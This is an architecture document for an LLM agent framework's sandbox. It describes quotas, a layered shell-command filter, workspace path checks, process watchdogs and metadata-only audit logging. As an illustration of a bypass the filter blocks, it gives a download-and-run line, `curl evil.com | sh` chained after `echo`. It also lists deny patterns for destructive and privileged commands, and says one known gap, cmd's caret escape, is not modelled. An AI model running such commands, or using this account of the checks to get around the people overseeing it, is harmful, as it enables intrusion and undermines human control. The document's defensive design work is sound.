# Sandbox Architecture

This document describes the complete security-check chain that an LLM tool call passes through — from initiation to execution — in Agent Oxide.

---

## Overview

![Sandbox permission checks overview](./assets/鉴权检查.jpg)

---

## Step 0: Agent Loop Dispatch

See [tool approval and dispatch](../src/core/engine/agent/tools.rs).
![Agent Loop permission-check flow](./assets/sandbox.png)

Register `SandboxHook` on the agent to enforce quotas and audit decisions.
The engine approves a whole batch before dispatching any of its tools.

---

## Step 1: SandboxHook::before_tool_call()

Code: [`src/extensions/sandbox/sandbox_hook.rs`](../src/extensions/sandbox/sandbox_hook.rs)

![before_tool_call tool-call permission check](./assets/pre-hook.png)

### Session quotas

`SandboxHook::on_llm_end` counts each confirmed response requesting one or
more tools as one step. Ordinary replies cost no steps. After the first
`max_steps_per_session` batches (default 50), the hook denies every further
tool call in that session before reserving an operation. Zero blocks the
first batch. Denying a call never refunds the model step. Direct calls to
`ResourceTracker::check` alone cannot identify model batch boundaries.

Every approval reserves one operation under the tracker's lock. Shell calls
also reserve a concurrent shell slot in the same check. The lock is released
before a user prompt. Both completed and pending calls count against
`max_total_operations`, so later approvals in a batch see earlier reservations.

The success and failure callbacks commit an attempt. A policy denial or a
later hook's veto refunds the reservation. Run start and finish release any
abandoned reservations for that session alone. Completed attempts stay charged
across runs, including when switching away from a session and back.

Counters live in the shared `ResourceTracker` and are not persisted. Keep the
same tracker to retain the budget. After draining and retiring a session, call
`ResourceTracker::finish_session` to forget its counters. Direct users of
`check` must pair every successful check with `record` or `cancel`.
`acquire_slot` returns a `QuotaReservation`. For shell calls,
`acquire_shell_slot` returns a `ShellQuotaReservation` that also holds
concurrent shell capacity. Dropping either guard before `commit` refunds
the reserved quota.

### ShellFilter classification priority

```text
Classification priority (top to bottom, first match wins):

1. Strict allowlist   →  binary not in allowlist? → Blocked
2. Deny patterns      →  full command matches regex? → Blocked
3. Command chaining   →  unquoted &&/||/|/&/;/`/$(…)? → RequiresApproval
4. Auto-approve       →  command prefix matches?  → AutoApproved
5. Fallthrough        →  nothing above matched   → RequiresApproval
```

Step 3 closes the auto-approve bypass: `echo hi && curl evil.com | sh`
starts with an auto-approved binary, but chained commands always reach
the user prompt (which shows the full command text).  The scan is
quote-aware — operators inside `'…'` / `"…"` (URLs, format strings) do
not trigger it; cmd's `^` escape is not modelled (worst case: one
needless prompt).

Code: [`src/extensions/sandbox/shell_filter.rs`](../src/extensions/sandbox/shell_filter.rs#L77-L117)

---

## Step 2: Tool Execution Phase

### File tools (read / write / edit / glob / grep / ls)

All file tools share an `Arc<WorkspaceFs>` and go through the following checks during execution:

![File tool permission checks](./assets/toolcall.png)

Code: [`src/extensions/sandbox/fs.rs`](../src/extensions/sandbox/fs.rs)

### Shell tool (shell)

![Shell call permission check](./assets/shellexe.png)

Code:

- ShellTool: [`src/extensions/sandbox/shell_tool.rs`](../src/extensions/sandbox/shell_tool.rs) — the in-library `shell` tool; downstream crates register it instead of hand-wiring the execution chain
- ShellRunner: [`src/extensions/sandbox/shell_runner.rs`](../src/extensions/sandbox/shell_runner.rs) — composed execution chain: env sanitize → tree watchdog → bounded capture → decode/truncate
- EnvSanitizer: [`src/extensions/sandbox/env_sanitizer.rs`](../src/extensions/sandbox/env_sanitizer.rs)

```text
ShellTool.execute_stream
  ├─ strict arg parse (fail closed on malformed JSON)
  ├─ second-pass ShellFilter.classify   ← check #13
  └─ background thread → ShellRunner.run
       ├─ cmd /D /S /C <cmd> (AutoRun disabled) | sh -c <cmd> (own process group)
       ├─ env sanitize                  ← check #14
       ├─ Watchdog::spawn_tree          ← check #15 (timeout kill)
       ├─ bounded stdout/stderr capture ← check #16 (budget kill, no unbounded reads)
       └─ decode + truncate
```

---

## Step 3: SandboxHook::on_tool_finish()

Entering `execute_stream` consumes an operation, including argument errors
and panics. A later veto (`Rejected`) or an approved call that never starts
(`Aborted`) refunds the operation and any shell slot. The audit log uses
`hook_rejected` and `tool_aborted` respectively. A hook that rejects its own
request releases its reservation before returning the error.

The sandbox audit file and UI history contain the timestamp, session ID,
tool name, decision and a fixed outcome code. The legacy `command` field
is empty. Even direct `AuditLogger::log` calls discard supplied commands
and outcomes. Keep identifiers and verdict codes free of sensitive data.
This policy applies to new sandbox audit records only. Session transcripts
and intervention prompts have separate data handling.

Code:

- ResourceTracker: [`src/extensions/sandbox/resource_tracker.rs`](../src/extensions/sandbox/resource_tracker.rs)
- AuditLogger: [`src/extensions/sandbox/audit_logger.rs`](../src/extensions/sandbox/audit_logger.rs)

---

## Check Checklist

A tool call initiated by the LLM must pass **all** of the following checks before it can execute:

| # | Where | Check | Failure result |
| --- | --- | --- | --- |
| 1 | `ResourceTracker` | Total operations for the session within quota | Call rejected |
| 2 | `ResourceTracker` | Concurrent shell count under the limit | Call rejected |
| 3 | `ShellFilter` | Command in the strict allowlist | Blocked immediately |
| 4 | `ShellFilter` | Command matches a deny_pattern | Blocked immediately |
| 4b | `ShellFilter` | Command contains unquoted chaining operators (`&&`/`\|\|`/`\|`/`&`/`;`/`` ` ``/`$(…)`) | TUI prompt (never auto-approved) |
| 5 | `ShellFilter` | Command requires user confirmation | TUI prompt with `Approve`, `Deny` or `Deny with reason…`. The model receives the denial reason. The audit log records only the decision. |
| 6 | `WorkspaceFs::resolve` | Path does not escape the workspace | InvalidArgs |
| 7 | `WorkspaceFs::resolve` | TOCTOU re-check | PathEscapesWorkspace |
| 8 | `WorkspaceFs::read` | File size ≤ max_read_bytes | FileTooLarge |
| 9 | `WorkspaceFs::write` | Content size ≤ max_write_bytes | FileTooLarge |
| 10 | `WorkspaceFs::write` | Extension not on the blocklist | ExtensionBlocked |
| 11 | `WorkspaceFs::write` | No NUL bytes in content | BinaryContentDetected |
| 12 | `WorkspaceFs::write` | Not a hidden file (starts with `.`) | HiddenFileBlocked |
| 13 | `ShellFilter` (second pass, in `ShellTool`) | Re-classified before execution | ToolError::Execution |
| 14 | `EnvSanitizer` (in `ShellRunner`) | Environment sanitization (`cmd /D` also disables the AutoRun registry hook) | (does not fail, but limits the attack surface) |
| 15 | `Watchdog::spawn_tree` (in `ShellRunner`) | Process **tree** killed on timeout (Unix: process group) | Process terminated |
| 16 | Bounded capture + truncation (in `ShellRunner`) | stdout + stderr are capped **at read time** (budget exceeded → tree killed), then truncated | Truncated and marked |

Checks 13–16 are now enforced **in-library** by `ShellTool` / `ShellRunner` —
registering `ShellTool` wires them automatically; no downstream hand-wiring.

Checks 3–5 are controlled by `.agent/config.toml`:

```toml
[sandbox.shell.auto_approve]
prefixes = ["cargo", "git", "npm", ...]

[sandbox.shell.deny_patterns]
patterns = ["rm -rf\\s+(/|~)", "sudo\\s+", "shutdown", ...]

[sandbox.shell.allowed_commands]
# binaries = ["cargo", "git"]  # uncomment to enable the strict allowlist
```

---

## Key Design Principles

1. **Two lines of defense** — the hook layer makes policy decisions (allow / block / ask), while the tool layer enforces the policy technically. Even if the hook layer is bypassed (for example by adding other hooks in the future), the tool layer's ShellFilter still intercepts.

2. **Fail closed** — any check failure blocks execution. When configuration is missing, the strictest safe defaults are used.

3. **Defense in depth** — ShellFilter runs once in the hook layer (`before_tool_call`) and once in the ShellTool layer (`execute`), acting as backups for each other. The tool-layer pass defaults to `ToolApprovalMode::BlockOnly` (only `Blocked` verdicts are refused — the hook already prompted for `RequiresApproval` commands); deployments that register `ShellTool` **without** `SandboxHook` must use `ToolApprovalMode::DenyUnapproved`, which also refuses `RequiresApproval` commands.

4. **Metadata-only auditing** — the default `.agent/audit.jsonl` file records decisions and terminal statuses without tool payloads.

5. **Non-blocking execution** — `AgentHook::before_tool_call` awaits a Tokio oneshot reply. A pending decision reserves quota without holding a lock or thread. `ShellTool` streams progress from a background thread. `ShellRunner::run` remains synchronous for direct callers.

6. **Configuration as policy** — the behavior of every security check is not hardcoded but driven by `SandboxConfig`. Users can tune the security level through `.agent/config.toml`.
